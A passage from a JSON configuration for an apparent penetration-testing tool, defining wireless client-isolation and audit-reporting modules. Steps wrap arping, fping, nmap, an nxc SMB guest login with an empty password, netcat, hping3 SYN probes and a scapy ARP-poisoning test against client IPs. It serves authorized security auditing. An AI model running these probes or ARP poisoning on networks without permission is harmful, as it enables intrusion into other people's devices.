          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Vendor Map Review",
          "label": "Vendor Map Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_vendor_map_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/probe/vendors.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Privacy Score Compute",
          "label": "Privacy Score Compute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_privacy_score_compute_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "privacy_score.py",
            "--in",
            "{artifacts}/probe/clusters.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ssid Leak Dedup",
          "label": "Ssid Leak Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_ssid_leak_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/probe/leaked_ssids.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Report Build",
          "label": "Probe Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "probe_report.py",
            "--in",
            "{artifacts}/probe/",
            "--out",
            "{artifacts}/probe_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.isolation-testing",
      "phase": "wireless",
      "label": "ISOLATION TESTING",
      "summary": "Client isolation and lateral reachability from wireless segment",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "cidr",
          "type": "ip/cidr",
          "required": true
        },
        {
          "key": "client_ip",
          "type": "ip/cidr",
          "required": false
        },
        {
          "key": "domain",
          "type": "domain",
          "required": false
        },
        {
          "key": "gw_ip",
          "type": "ip/cidr",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Arp Sweep Clients",
          "label": "Arp Sweep Clients",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_arp_sweep_clients_arping.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "arping",
          "args": [
            "-I",
            "{iface}",
            "{cidr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Icmp Client Sweep",
          "label": "Icmp Client Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_icmp_client_sweep_fping.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "fping",
          "args": [
            "-g",
            "{cidr}",
            "-c",
            "2"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Port Sweep",
          "label": "Client Port Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_client_port_sweep_nmap.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "nmap",
          "args": [
            "-e",
            "{iface}",
            "-sn",
            "--top-ports",
            "100",
            "{cidr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cross Client Smb Probe",
          "label": "Cross Client Smb Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_cross_client_smb_probe_nxc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{cidr}",
            "-u",
            "guest",
            "-p",
            ""
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Web Reach Test",
          "label": "Client Web Reach Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_client_web_reach_test_curl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "http://{client_ip}/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cross Port Reach Test",
          "label": "Cross Port Reach Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_cross_port_reach_test_nc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "nc",
          "args": [
            "-w",
            "10",
            "-zv",
            "{client_ip}",
            "445"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Isolation Policy Probe",
          "label": "Isolation Policy Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_isolation_policy_probe_hping3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "hping3",
          "args": [
            "-S",
            "-p",
            "22",
            "-c",
            "3",
            "{client_ip}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Scapy Arp Poison Test",
          "label": "Scapy Arp Poison Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_scapy_arp_poison_test_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "scapy_arp_test.py",
            "--iface",
            "{iface}",
            "--target",
            "{client_ip}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Internal Dns Leak Test",
          "label": "Internal Dns Leak Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_internal_dns_leak_test_dig.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{client_ip}",
            "{domain}",
            "+short",
            "+time=2",
            "+tries=1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Reachable Host Extract",
          "label": "Reachable Host Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_reachable_host_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-E",
            "is alive",
            "{artifacts}/iso/fping.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Reachable Host Dedup",
          "label": "Reachable Host Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_reachable_host_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/iso/reachable.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Reachable Host Count",
          "label": "Reachable Host Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_reachable_host_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/iso/reachable.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iso Artifact Verify",
          "label": "Iso Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_iso_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/iso/reachable.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iso Evidence Hash",
          "label": "Iso Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_iso_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/iso/reachable.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Gateway Reach Confirm",
          "label": "Gateway Reach Confirm",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_gateway_reach_confirm_ping.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "ping",
          "args": [
            "-c",
            "4",
            "{gw_ip}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iso Report Build",
          "label": "Iso Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_iso_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "iso_report.py",
            "--in",
            "{artifacts}/iso/",
            "--out",
            "{artifacts}/iso_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Smb Hit Review",
          "label": "Smb Hit Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_isolation_testing_smb_hit_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "cidr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cidr"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "gw_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw_ip"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/iso/smb_hits.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.audit-reporting",
      "phase": "wireless",
      "label": "AUDIT REPORTING",
      "summary": "Consolidate wireless findings into final audit artifacts",
      "risk": "R0",
      "noise": "silent",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "domain",
          "type": "domain",
          "required": false,
          "default": ""
        }
      ],
      "operations": [
        {
          "name": "Master Report Build",
          "label": "Master Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_master_report_build_python3.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "wireless_master.py",
            "--indir",
            "{artifacts}/",
            "--out",
            "{artifacts}/wireless_report.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Ap Inventory Merge",
          "label": "Ap Inventory Merge",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_ap_inventory_merge_cat.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/ap_inventory.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Handshake Log Merge",
          "label": "Handshake Log Merge",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_handshake_log_merge_cat.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/hs_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Critical Finding Sweep",
          "label": "Critical Finding Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_critical_finding_sweep_grep.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-riE",
            "wep|opn|cracked|pixie|bypass",
            "{artifacts}/wireless_report.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Report Line Count",
          "label": "Report Line Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_report_line_count_wc.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/wireless_report.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Report Artifact Verify",
          "label": "Report Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_report_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/wireless_report.md",
            "{artifacts}/wireless_master.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Report Hash Snapshot",
          "label": "Report Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_report_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/wireless_report.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Finding Dedup Sort",
          "label": "Finding Dedup Sort",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_finding_dedup_sort_sort.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/findings.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Risk Score Compute",
          "label": "Risk Score Compute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_risk_score_compute_python3.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "risk_score.py",
            "--in",
            "{artifacts}/findings.txt",
            "--out",
            "{artifacts}/risk.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Evidence Manifest Build",
          "label": "Evidence Manifest Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_evidence_manifest_build_ls.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-lh",
            "{artifacts}/cap/",
            "{artifacts}/hs/",
            "{artifacts}/pmkid/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Baseline Findings Diff",
          "label": "Baseline Findings Diff",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_baseline_findings_diff_diff.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "diff",
          "args": [
            "{artifacts}/findings_prev.txt",
            "{artifacts}/findings.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Final Report Review",
          "label": "Final Report Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_final_report_review_cat.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/wireless_report.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Executive Summary Build",
          "label": "Executive Summary Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_executive_summary_build_python3.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "exec_summary.py",
            "--in",
            "{artifacts}/wireless_master.json",
            "--out",
            "{artifacts}/wireless_exec.md"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Remediation Tag Sweep",
          "label": "Remediation Tag Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_audit_reporting_remediation_tag_sweep_grep.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-riE",
            "wpa3|pmf|rotation|isolation",
            "{artifacts}/wireless_exec.md"
